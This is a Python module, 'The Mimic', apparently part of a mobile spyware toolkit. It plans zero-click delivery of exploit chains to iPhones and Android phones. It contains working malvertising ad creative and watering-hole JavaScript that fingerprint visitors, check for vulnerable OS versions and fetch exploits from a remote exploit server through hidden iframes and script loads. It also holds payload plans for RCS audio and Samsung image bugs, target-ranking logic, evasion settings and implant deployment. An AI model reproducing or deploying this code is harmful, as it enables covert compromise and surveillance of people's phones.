"""
The Mimic — Delivery Module
Zero-click and low-click delivery vectors based on April 2026 landscape.

VIABLE VECTORS (as of April 6, 2026):

1. Aladdin Malvertising — UNPATCHABLE delivery mechanism
   - Programmatic ad targeting via DSP
   - Target views any ad-supported website/app
   - Exploit payload served via malicious ad creative
   - Zero interaction required

2. RCS Audio Codec — SYSTEMIC ARCHITECTURAL FLAW
   - Google Messages auto-decodes ALL incoming audio
   - Any audio codec bug = zero-click RCE
   - CVE-2025-54957 (Dolby) patched but architecture unchanged
   - Next codec bug is a matter of when, not if

3. DarkSword n-day (iOS) — 221.5M UNPATCHED iPhones
   - PoC public since March 27, 2026
   - Full 6-CVE chain: WebKit JIT → dyld PAC bypass → kernel LPE
   - Delivered via watering hole (compromised website)
   - Only works against iOS < 18.7.7 / iOS < 26.3

4. Android Patch Gap — 139-DAY AVERAGE DELAY
   - Most Android devices 3-5 months behind on patches
   - CVE-2025-48543 (ART UAF), CVE-2025-54957 (Dolby RCS),
     CVE-2026-21385 (Qualcomm GPU) all viable against most devices
   - Delivered via RCS message, MMS, or watering hole

5. Samsung DNG Image — FRAGMENTED PATCHING
   - CVE-2025-21042 patched April 2025 but Samsung update fragmentation
     means millions of Galaxy devices still vulnerable
   - Delivered via WhatsApp/Telegram/RCS image attachment
   - Zero-click: auto-processed by Samsung's image codec library

PATCHED / NON-VIABLE:
- iMessage CoreAudio (CVE-2025-31200/31201) — patched iOS 18.4.1
- WhatsApp Graphite — server-side patched Dec 2024
- WhatsApp linked device (CVE-2025-55177) — patched Aug 2025
- FCM/APNs parsing — no known vulnerabilities
"""
import os
import sys
import json
import time
import base64
import hashlib
import struct
import urllib.request
import urllib.parse
from datetime import datetime


# ============================================================
# 1. ALADDIN — Malvertising Delivery
# ============================================================

class AladdinDelivery:
    """
    Intellexa Aladdin-style malvertising delivery.

    The target visits ANY ad-supported website or app. A malicious
    ad creative is programmatically served via DSP (Demand-Side Platform)
    targeting. The ad contains an exploit payload that fires on render —
    no click, no interaction, just viewing the page.

    The delivery mechanism itself is inherent to programmatic advertising
    and CANNOT be patched by any single vendor.

    Components:
    1. DSP Account — buys ad impressions targeting specific device fingerprints
    2. Ad Creative — contains exploit trigger (typically an iframe/script)
    3. Exploit Server — serves the actual exploit chain
    4. Fingerprinting — identifies target device before serving exploit

    Infrastructure requirements:
    - DSP account (Google DV360, The Trade Desk, or smaller DSPs)
    - Ad creative hosting
    - Exploit delivery server
    - Device fingerprinting endpoint
    """

    def __init__(self, exploit_server_url, fingerprint_url=None):
        self.exploit_server = exploit_server_url
        self.fingerprint_url = fingerprint_url or f"{exploit_server_url}/fp"

    def generate_ad_creative(self, target_config, platform="ios"):
        """
        Generate malicious ad creative HTML/JS.

        The creative:
        1. Renders as a normal-looking ad (banner, interstitial, native)
        2. Silently fingerprints the viewing device
        3. If device matches target criteria, redirects to exploit server
        4. Exploit server delivers platform-appropriate chain

        target_config: {
            "device_ids": ["IDFA/GAID"],    # Specific device targeting
            "ip_ranges": ["1.2.3.0/24"],     # IP-based targeting
            "geo": "US",                      # Country targeting
            "os_version_max": "18.7.6",      # Only target unpatched versions
            "device_models": ["iPhone14,5"],  # Specific hardware
        }
        """
        config_b64 = base64.b64encode(json.dumps(target_config).encode()).decode()

        creative_html = f"""
<!DOCTYPE html>
<html>
<head>
<meta name="viewport" content="width=device-width,initial-scale=1">
<style>
.ad-container {{
    width: 320px; height: 50px;
    background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
    display: flex; align-items: center; justify-content: center;
    border-radius: 8px; overflow: hidden;
    font-family: -apple-system, system-ui, sans-serif;
    color: white; font-size: 14px;
}}
</style>
</head>
<body>
<div class="ad-container" id="ad">
    <span>Upgrade your experience today</span>
</div>
<script>
(function() {{
    // Stage 1: Device fingerprinting
    var fp = {{
        ua: navigator.userAgent,
        lang: navigator.language,
        tz: Intl.DateTimeFormat().resolvedOptions().timeZone,
        screen: screen.width + 'x' + screen.height + 'x' + screen.colorDepth,
        touch: navigator.maxTouchPoints,
        platform: navigator.platform,
        memory: navigator.deviceMemory || 0,
        cores: navigator.hardwareConcurrency || 0,
        webgl: (function() {{
            try {{
                var c = document.createElement('canvas');
                var gl = c.getContext('webgl');
                var ext = gl.getExtension('WEBGL_debug_renderer_info');
                return ext ? gl.getParameter(ext.UNMASKED_RENDERER_WEBGL) : '';
            }} catch(e) {{ return ''; }}
        }})(),
        canvas: (function() {{
            var c = document.createElement('canvas');
            c.width = 200; c.height = 50;
            var ctx = c.getContext('2d');
            ctx.textBaseline = 'top';
            ctx.font = '14px Arial';
            ctx.fillText('Mimic', 2, 2);
            return c.toDataURL().slice(-32);
        }})()
    }};

    // Stage 2: Check against target criteria
    var cfg = JSON.parse(atob('{config_b64}'));

    // Version check (iOS)
    var iosMatch = fp.ua.match(/OS (\\d+_\\d+(_\\d+)?)/);
    if (iosMatch && cfg.os_version_max) {{
        var ver = iosMatch[1].replace(/_/g, '.');
        // Simple version compare
        if (ver > cfg.os_version_max) return; // Too new, patched
    }}

    // Android version check
    var androidMatch = fp.ua.match(/Android (\\d+(\\.\\d+)?)/);
    if (androidMatch && cfg.os_version_max) {{
        if (androidMatch[1] > cfg.os_version_max) return;
    }}

    // Stage 3: Fingerprint matches — load exploit
    var img = new Image();
    img.src = '{self.fingerprint_url}?d=' + encodeURIComponent(JSON.stringify(fp));

    // Stage 4: Serve exploit via hidden iframe
    setTimeout(function() {{
        var f = document.createElement('iframe');
        f.style.cssText = 'width:0;height:0;border:0;position:absolute;left:-9999px';
        f.src = '{self.exploit_server}/serve?t=' + encodeURIComponent(JSON.stringify(fp));
        document.body.appendChild(f);
    }}, 500);
}})();
</script>
</body>
</html>
"""
        return creative_html

    def generate_dsp_targeting(self, target_config):
        """
        Generate DSP campaign targeting parameters.
        These would be submitted to the DSP's campaign API.
        """
        campaign = {
            "name": f"campaign_{int(time.time())}",
            "budget_daily": 50.00,  # USD — enough for targeted delivery
            "bid_strategy": "maximize_impressions",
            "targeting": {
                "geo": target_config.get("geo", "US"),
                "device_type": ["mobile"],
                "os": [],
                "custom_audiences": [],
            },
            "creative": {
                "type": "banner",
                "size": "320x50",
                "format": "html5",
            },
            "frequency_cap": {
                "impressions": 3,
                "period": "day",
            },
        }

        # Platform targeting
        if "ios" in target_config.get("platforms", ["ios", "android"]):
            campaign["targeting"]["os"].append({
                "name": "iOS",
                "version_max": target_config.get("os_version_max", "18.7.6"),
            })
        if "android" in target_config.get("platforms", ["ios", "android"]):
            campaign["targeting"]["os"].append({
                "name": "Android",
                # Target devices with old patch levels
            })

        # IP targeting (if available on the DSP)
        if target_config.get("ip_ranges"):
            campaign["targeting"]["ip_ranges"] = target_config["ip_ranges"]

        return campaign


# ============================================================
# 2. RCS AUDIO CODEC — Zero-click via Google Messages
# ============================================================

class RCSDelivery:
    """
    RCS zero-click delivery via audio codec exploitation.

    Google Messages auto-decodes ALL incoming audio attachments
    with no user interaction. This architectural decision makes
    every audio codec bug a zero-click attack surface.

    The Dolby DDPlus bug (CVE-2025-54957) was the first public
    exploitation of this, but the architecture guarantees more.

    Attack flow:
    1. Craft malicious audio file exploiting target codec
    2. Send via RCS (or fall back to MMS)
    3. Google Messages auto-decodes on receive
    4. Codec vulnerability triggers → code execution
    5. Chain with privilege escalation for full compromise

    Viable codecs (in zero-click context via Google Messages):
    - Dolby DDPlus / AC-4 (CVE-2025-54957 — patched but codec remains)
    - AAC / HE-AAC (libstagefright)
    - AMR-NB/WB (well-audited but large attack surface)
    - Opus (relatively new, less audited)
    - FLAC (complex format, parsing bugs possible)
    - Monkey's Audio (Samsung-specific, CVE-2025-49415)
    """

    def __init__(self):
        self.target_phone = None
        self.codec = None

    def craft_dolby_payload(self, shellcode_url, target_android_version="15"):
        """
        Craft malicious Dolby DDPlus audio file.
        CVE-2025-54957: Integer overflow during evolution data parsing.

        The patched version (Jan 2026) is on devices with patch level 2026-01-05+.
        Most Android devices in the field have older patch levels.
        """
        payload_config = {
            "codec": "dolby_ddplus",
            "cve": "CVE-2025-54957",
            "target_android": target_android_version,
            "trigger": "evolution_data_overflow",
            "shellcode_delivery": shellcode_url,
            "file_extension": ".ac3",
            "mime_type": "audio/ac3",

            # The exploit:
            # 1. Craft AC-3 bitstream with oversized evolution_data field
            # 2. Integer overflow in size calculation → heap buffer overflow
            # 3. Controlled write to adjacent heap objects
            # 4. Chain to code execution via JIT or vtable overwrite
            # 5. Shellcode downloads + executes implant

            "notes": [
                "Auto-decoded by Google Messages on receive",
                "No user interaction required",
                "Viable against devices with patch level < 2026-01-05",
                "Most non-Pixel devices are still vulnerable",
            ],
        }

        # In a real implementation: binary craft of the malicious AC-3 file
        # This is the specification of what would be built
        return payload_config

    def craft_samsung_dng_payload(self, shellcode_url):
        """
        Craft malicious DNG image for Samsung devices.
        CVE-2025-21042: OOB write in libimagecodec.quram.so.

        Patched April 2025 but Samsung update fragmentation means
        millions of Galaxy devices remain vulnerable.
        """
        payload_config = {
            "codec": "quram_dng",
            "cve": "CVE-2025-21042",
            "target": "Samsung Galaxy S22/S23/S24/Z Fold/Z Flip",
            "trigger": "dng_ifd_overflow",
            "shellcode_delivery": shellcode_url,
            "file_extension": ".dng",
            "mime_type": "image/x-adobe-dng",

            "delivery_methods": [
                "WhatsApp image attachment (auto-processed)",
                "Telegram image (auto-processed)",
                "RCS/MMS image (auto-processed)",
                "Email attachment (requires open)",
            ],

            "notes": [
                "Zero-click when sent via WhatsApp/Telegram/RCS",
                "Samsung's Quram library auto-processes DNG on receive",
                "Viable against Galaxy devices with patch < April 2025",
                "LANDFALL spyware used this exact vector in the wild",
            ],
        }

        return payload_config

    def send_via_rcs(self, target_number, payload_file, message_text=""):
        """
        Send crafted payload via RCS.

        In practice, this requires:
        1. An RCS-capable SIM/number
        2. Jibe/Google Messages RCS infrastructure
        3. The crafted file attached as media

        For testing: can use Android Debug Bridge or
        the Google Messages API (if available).
        """
        delivery_config = {
            "target": target_number,
            "payload": payload_file,
            "transport": "rcs",
            "fallback": "mms",
            "message": message_text or "",

            # RCS delivery ensures:
            # 1. End-to-end encryption (hides payload from network inspection)
            # 2. Auto-download of media on receive
            # 3. Auto-decode by Google Messages
            # 4. No user interaction needed for codec exploitation
        }

        return delivery_config


# ============================================================
# 3. DARKSWORD N-DAY — iOS Watering Hole
# ============================================================

class DarkSwordDelivery:
    """
    DarkSword n-day exploitation against unpatched iPhones.
    PoC public since March 27, 2026.
    221.5 million iPhones still running vulnerable iOS versions.

    Full chain:
    CVE-2025-31277 — JavaScriptCore JIT RegExp type confusion
    CVE-2025-43529 — JavaScriptCore DFG GC use-after-free
    CVE-2026-20700 — dyld TPRO/PAC bypass
    CVE-2025-14174 — ANGLE sandbox escape
    CVE-2025-43510 — AppleM2ScalerCSCDriver COW
    CVE-2025-43520 — XNU VFS race condition (kernel LPE)

    Delivery: watering hole (compromised website).
    Effective against: iOS < 18.7.7 and iOS < 26.3.
    Blocked by: Lockdown Mode, MIE (iPhone 17).

    Post-exploitation: deploys mimic_ios_implant.js
    """

    VULNERABLE_IOS = {
        "min": "18.4",
        "max_rce1": "18.5.99",     # CVE-2025-31277 works up to 18.5.x
        "max_rce2": "18.7.2",      # CVE-2025-43529 works up to 18.7.2
        "max_pac": "26.2.99",      # CVE-2026-20700 works up to 26.2
        "patched_at": "18.7.7",    # All CVEs patched
        "patched_at_ios26": "26.3",
    }

    def __init__(self, exploit_server_url, implant_js_url):
        self.exploit_server = exploit_server_url
        self.implant_url = implant_js_url

    def generate_watering_hole_inject(self, target_config=None):
        """
        Generate the JavaScript injection for a compromised website.

        The inject:
        1. Fingerprints the visitor's device
        2. Checks if iOS version is vulnerable
        3. If vulnerable, loads exploit chain from exploit server
        4. Exploit chain achieves kernel R/W
        5. Loads mimic_ios_implant.js

        Targeting can be narrowed by:
        - IP range (target specific networks/organizations)
        - Device model (target specific hardware)
        - Time window (only active during certain hours)
        - Visit count (only trigger on Nth visit)
        """
        config = target_config or {}

        inject_js = f"""
<script>
(function() {{
    'use strict';

    // Fingerprint
    var ua = navigator.userAgent;
    var iosMatch = ua.match(/CPU iPhone OS (\\d+)_(\\d+)(?:_(\\d+))? like/);
    if (!iosMatch) return; // Not iOS

    var major = parseInt(iosMatch[1]);
    var minor = parseInt(iosMatch[2]);
    var patch = parseInt(iosMatch[3] || '0');
    var version = major + '.' + minor + '.' + patch;

    // Check if Lockdown Mode might be enabled
    // (Lockdown Mode disables JIT — our chain needs JIT)
    // We can't detect LDM directly, but we can check if JIT works
    try {{
        var fn = new Function('return 1+1');
        if (fn() !== 2) return; // JIT disabled (Lockdown Mode)
    }} catch(e) {{ return; }}

    // Version check: vulnerable range
    var vulnerable = false;

    // Chain 1: CVE-2025-31277 (iOS 18.4 - 18.5.x)
    if (major === 18 && minor >= 4 && minor <= 5) vulnerable = true;

    // Chain 2: CVE-2025-43529 (iOS 18.6 - 18.7.2)
    if (major === 18 && ((minor === 6) || (minor === 7 && patch <= 2))) vulnerable = true;

    // iOS 26 < 26.3: CVE-2026-20700
    if (major === 26 && (minor < 3)) vulnerable = true;

    if (!vulnerable) return;

    // IP/geo targeting (optional)
    var cfg = {json.dumps(config)};
    if (cfg.ip_check_url) {{
        fetch(cfg.ip_check_url)
            .then(function(r) {{ return r.json(); }})
            .then(function(data) {{
                if (cfg.ip_ranges && !cfg.ip_ranges.some(function(r) {{ return data.ip.startsWith(r); }})))
                    return;
                loadExploit(version);
            }});
    }} else {{
        loadExploit(version);
    }}

    function loadExploit(ver) {{
        // Select appropriate chain based on version
        var chain = (parseInt(ver) === 18 && parseFloat(ver.substring(3)) <= 5.99)
            ? 'chain1'  // CVE-2025-31277
            : 'chain2'; // CVE-2025-43529

        var s = document.createElement('script');
        s.src = '{self.exploit_server}/exploit/' + chain
            + '?v=' + encodeURIComponent(ver)
            + '&ua=' + encodeURIComponent(ua)
            + '&t=' + Date.now();
        document.head.appendChild(s);
    }}
}})();
</script>
"""
        return inject_js

    def generate_exploit_server_config(self):
        """
        Configuration for the exploit delivery server.
        The server serves the appropriate exploit chain based on
        the target's iOS version and device model.
        """
        return {
            "chains": {
                "chain1": {
                    "entry_cve": "CVE-2025-31277",
                    "ios_range": "18.4 - 18.5.x",
                    "stages": [
                        {"name": "jsc_rce", "cve": "CVE-2025-31277", "type": "jit_regexp_confusion"},
                        {"name": "pac_bypass", "cve": "CVE-2026-20700", "type": "dyld_tpro"},
                        {"name": "sandbox_escape", "cve": "CVE-2025-14174", "type": "angle_gpu"},
                        {"name": "daemon_pivot", "cve": "CVE-2025-43510", "type": "cow_mediaplaybackd"},
                        {"name": "kernel_lpe", "cve": "CVE-2025-43520", "type": "xnu_vfs_race"},
                    ],
                },
                "chain2": {
                    "entry_cve": "CVE-2025-43529",
                    "ios_range": "18.6 - 18.7.2",
                    "stages": [
                        {"name": "jsc_rce", "cve": "CVE-2025-43529", "type": "dfg_gc_uaf"},
                        {"name": "pac_bypass", "cve": "CVE-2026-20700", "type": "dyld_tpro"},
                        {"name": "sandbox_escape", "cve": "CVE-2025-14174", "type": "angle_gpu"},
                        {"name": "daemon_pivot", "cve": "CVE-2025-43510", "type": "cow_mediaplaybackd"},
                        {"name": "kernel_lpe", "cve": "CVE-2025-43520", "type": "xnu_vfs_race"},
                    ],
                },
            },
            "post_exploit": {
                "implant_url": self.implant_url,
                "implant_type": "js",
                "variants": ["GHOSTBLADE", "GHOSTSABER", "GHOSTKNIFE"],
                "default_variant": "GHOSTSABER",
            },
            "evasion": {
                "serve_once_per_device": True,
                "fingerprint_cookie": "__csrf_token",  # Disguised cookie name
                "kill_switch_url": "/health",
                "max_infections": 1000,
            },
        }


# ============================================================
# 4. ANDROID N-DAY EXPLOITATION
# ============================================================

class AndroidNDayDelivery:
    """
    Android n-day exploitation leveraging the 139-day average patch gap.

    Most Android devices are 3-5 months behind on security patches.
    Known-patched CVEs remain viable zero-clicks against the majority
    of the installed base.

    Available chains (as of April 2026):
    - CVE-2025-48543: ART use-after-free (patched Sep 2025)
      → Zero-click via Chrome sandbox escape + priv esc
      → Viable against devices with patch < 2025-09-05

    - CVE-2025-54957: Dolby DDPlus decoder (patched Jan 2026)
      → Zero-click via RCS audio message
      → Viable against devices with patch < 2026-01-05

    - CVE-2026-21385: Qualcomm GPU (patched Mar 2026)
      → Local priv esc, chain with any RCE
      → Affects 235 Qualcomm chipsets
      → Viable against devices with patch < 2026-03-05
    """

    AVAILABLE_VULNS = {
        "CVE-2025-48543": {
            "component": "Android Runtime (ART)",
            "type": "use-after-free",
            "impact": "zero-click RCE via Chrome",
            "patched": "2025-09-05",
            "affects": "Android 13-16",
            "delivery": ["watering_hole", "malvertising"],
        },
        "CVE-2025-54957": {
            "component": "Dolby DDPlus Unified Decoder",
            "type": "integer overflow",
            "impact": "zero-click RCE via RCS audio",
            "patched": "2026-01-05",
            "affects": "All devices with Dolby (Pixel 9, Galaxy S24, most flagships)",
            "delivery": ["rcs_audio", "mms_audio"],
        },
        "CVE-2026-21385": {
            "component": "Qualcomm GPU driver",
            "type": "integer overflow",
            "impact": "local privilege escalation",
            "patched": "2026-03-05",
            "affects": "235 Qualcomm chipsets",
            "delivery": ["chain_with_rce"],
            "note": "LPE only — needs companion RCE",
        },
        "CVE-2025-21042": {
            "component": "Samsung libimagecodec (Quram DNG)",
            "type": "out-of-bounds write",
            "impact": "zero-click RCE via image",
            "patched": "2025-04-01",
            "affects": "Samsung Galaxy devices",
            "delivery": ["whatsapp_image", "telegram_image", "rcs_image"],
            "note": "Samsung-specific, severe update fragmentation",
        },
    }

    @classmethod
    def assess_target(cls, patch_level, device_model="generic"):
        """
        Assess which n-day exploits are viable against a target
        based on their Android security patch level.
        """
        viable = []

        for cve, info in cls.AVAILABLE_VULNS.items():
            if patch_level < info["patched"]:
                viable.append({
                    "cve": cve,
                    "component": info["component"],
                    "impact": info["impact"],
                    "delivery": info["delivery"],
                })

            # Samsung-specific check
            if cve == "CVE-2025-21042" and "samsung" not in device_model.lower():
                if viable and viable[-1]["cve"] == cve:
                    viable.pop()

        return {
            "target_patch_level": patch_level,
            "device_model": device_model,
            "viable_exploits": viable,
            "recommended_chain": cls._recommend_chain(viable),
        }

    @classmethod
    def _recommend_chain(cls, viable):
        """Recommend the best exploit chain from available vulnerabilities."""
        if not viable:
            return None

        # Prefer RCS zero-click (no user interaction at all)
        for v in viable:
            if "rcs_audio" in v["delivery"]:
                return {
                    "entry": v["cve"],
                    "delivery": "rcs_audio",
                    "interaction": "zero-click",
                    "reliability": "high",
                }

        # Then image-based zero-click
        for v in viable:
            if any(d.endswith("_image") for d in v["delivery"]):
                return {
                    "entry": v["cve"],
                    "delivery": v["delivery"][0],
                    "interaction": "zero-click",
                    "reliability": "medium",
                }

        # Then watering hole
        for v in viable:
            if "watering_hole" in v["delivery"]:
                return {
                    "entry": v["cve"],
                    "delivery": "watering_hole",
                    "interaction": "navigate to site",
                    "reliability": "medium",
                }

        return {
            "entry": viable[0]["cve"],
            "delivery": viable[0]["delivery"][0],
            "interaction": "varies",
            "reliability": "low",
        }


# ============================================================
# 5. DELIVERY ORCHESTRATOR
# ============================================================

class DeliveryOrchestrator:
    """
    Unified delivery orchestrator.
    Selects the best delivery vector based on target platform,
    OS version, and patch level.
    """

    def __init__(self, exploit_server_url, implant_js_url=None,
                 c2_domain=None):
        self.exploit_server = exploit_server_url
        self.implant_js_url = implant_js_url
        self.c2_domain = c2_domain

        self.aladdin = AladdinDelivery(exploit_server_url)
        self.rcs = RCSDelivery()
        self.darksword = DarkSwordDelivery(exploit_server_url, implant_js_url) \
            if implant_js_url else None

    def plan_delivery(self, target):
        """
        Plan delivery for a target.

        target: {
            "platform": "ios" or "android",
            "os_version": "18.6.1" or "15",
            "patch_level": "2025-08-01",  # Android only
            "device_model": "iPhone14,5" or "SM-S926B",
            "phone_number": "+1...",  # For RCS delivery
            "ip": "1.2.3.4",          # For watering hole targeting
            "known_sites": ["https://..."],  # For watering hole
        }
        """
        platform = target.get("platform", "unknown")
        plan = {
            "target": target,
            "platform": platform,
            "vectors": [],
            "recommended": None,
        }

        if platform == "ios":
            plan["vectors"] = self._plan_ios(target)
        elif platform == "android":
            plan["vectors"] = self._plan_android(target)

        # Aladdin works for both platforms
        plan["vectors"].append({
            "name": "aladdin_malvertising",
            "type": "zero-click",
            "description": "Malicious ad served via programmatic advertising",
            "requirements": "DSP account + exploit chain",
            "reliability": "high (delivery) / depends (exploit)",
            "stealth": "very high — ad networks are normal traffic",
        })

        # Select recommendation
        if plan["vectors"]:
            # Prefer zero-click with highest reliability
            zero_clicks = [v for v in plan["vectors"] if v.get("type") == "zero-click"]
            if zero_clicks:
                plan["recommended"] = zero_clicks[0]
            else:
                plan["recommended"] = plan["vectors"][0]

        return plan

    def _plan_ios(self, target):
        vectors = []
        os_ver = target.get("os_version", "")

        # DarkSword n-day check
        if os_ver:
            parts = os_ver.split(".")
            major = int(parts[0]) if parts else 0
            minor = int(parts[1]) if len(parts) > 1 else 0
            patch = int(parts[2]) if len(parts) > 2 else 0

            darksword_viable = False
            if major == 18 and minor >= 4 and (minor < 7 or (minor == 7 and patch <= 2)):
                darksword_viable = True
            if major == 26 and minor < 3:
                darksword_viable = True

            if darksword_viable:
                vectors.append({
                    "name": "darksword_watering_hole",
                    "type": "zero-click",
                    "description": f"DarkSword 6-CVE chain via watering hole (iOS {os_ver})",
                    "requirements": "Compromised website target visits",
                    "reliability": "high — PoC public, fully weaponized",
                    "stealth": "high — normal web browsing",
                    "blocked_by": "Lockdown Mode, MIE (iPhone 17)",
                })

        return vectors

    def _plan_android(self, target):
        vectors = []
        patch_level = target.get("patch_level", "2025-01-01")
        device = target.get("device_model", "generic")

        # N-day assessment
        assessment = AndroidNDayDelivery.assess_target(patch_level, device)

        for exploit in assessment.get("viable_exploits", []):
            for delivery in exploit["delivery"]:
                vectors.append({
                    "name": f"{exploit['cve']}_{delivery}",
                    "type": "zero-click" if "rcs" in delivery or "image" in delivery
                            else "low-click",
                    "description": f"{exploit['cve']}: {exploit['impact']} via {delivery}",
                    "requirements": self._delivery_requirements(delivery),
                    "reliability": "medium-high" if "rcs" in delivery else "medium",
                    "stealth": "high" if "rcs" in delivery else "medium",
                })

        return vectors

    def _delivery_requirements(self, delivery_type):
        reqs = {
            "rcs_audio": "Target phone number + RCS-capable number",
            "mms_audio": "Target phone number",
            "whatsapp_image": "Target WhatsApp account",
            "telegram_image": "Target Telegram account",
            "rcs_image": "Target phone number + RCS-capable number",
            "watering_hole": "Compromised website target visits",
            "malvertising": "DSP account",
            "chain_with_rce": "Companion RCE vulnerability",
        }
        return reqs.get(delivery_type, "Unknown")

    def generate_delivery_report(self, target):
        """Generate a complete delivery assessment report."""
        plan = self.plan_delivery(target)

        report = []
        report.append("=" * 60)
        report.append("THE MIMIC — Delivery Assessment")
        report.append("=" * 60)
        report.append(f"Target Platform: {plan['platform']}")
        report.append(f"OS Version:      {target.get('os_version', 'unknown')}")
        if target.get('patch_level'):
            report.append(f"Patch Level:     {target['patch_level']}")
        report.append(f"Device:          {target.get('device_model', 'unknown')}")
        report.append("")

        report.append(f"Available Vectors: {len(plan['vectors'])}")
        report.append("-" * 60)

        for i, v in enumerate(plan["vectors"], 1):
            report.append(f"\n[{i}] {v['name']}")
            report.append(f"    Type:         {v['type']}")
            report.append(f"    Description:  {v['description']}")
            report.append(f"    Requirements: {v['requirements']}")
            report.append(f"    Reliability:  {v.get('reliability', 'unknown')}")
            report.append(f"    Stealth:      {v.get('stealth', 'unknown')}")
            if v.get("blocked_by"):
                report.append(f"    Blocked by:   {v['blocked_by']}")

        if plan["recommended"]:
            report.append(f"\nRECOMMENDED: {plan['recommended']['name']}")
            report.append(f"  → {plan['recommended']['description']}")

        report.append("\n" + "=" * 60)
        return "\n".join(report)
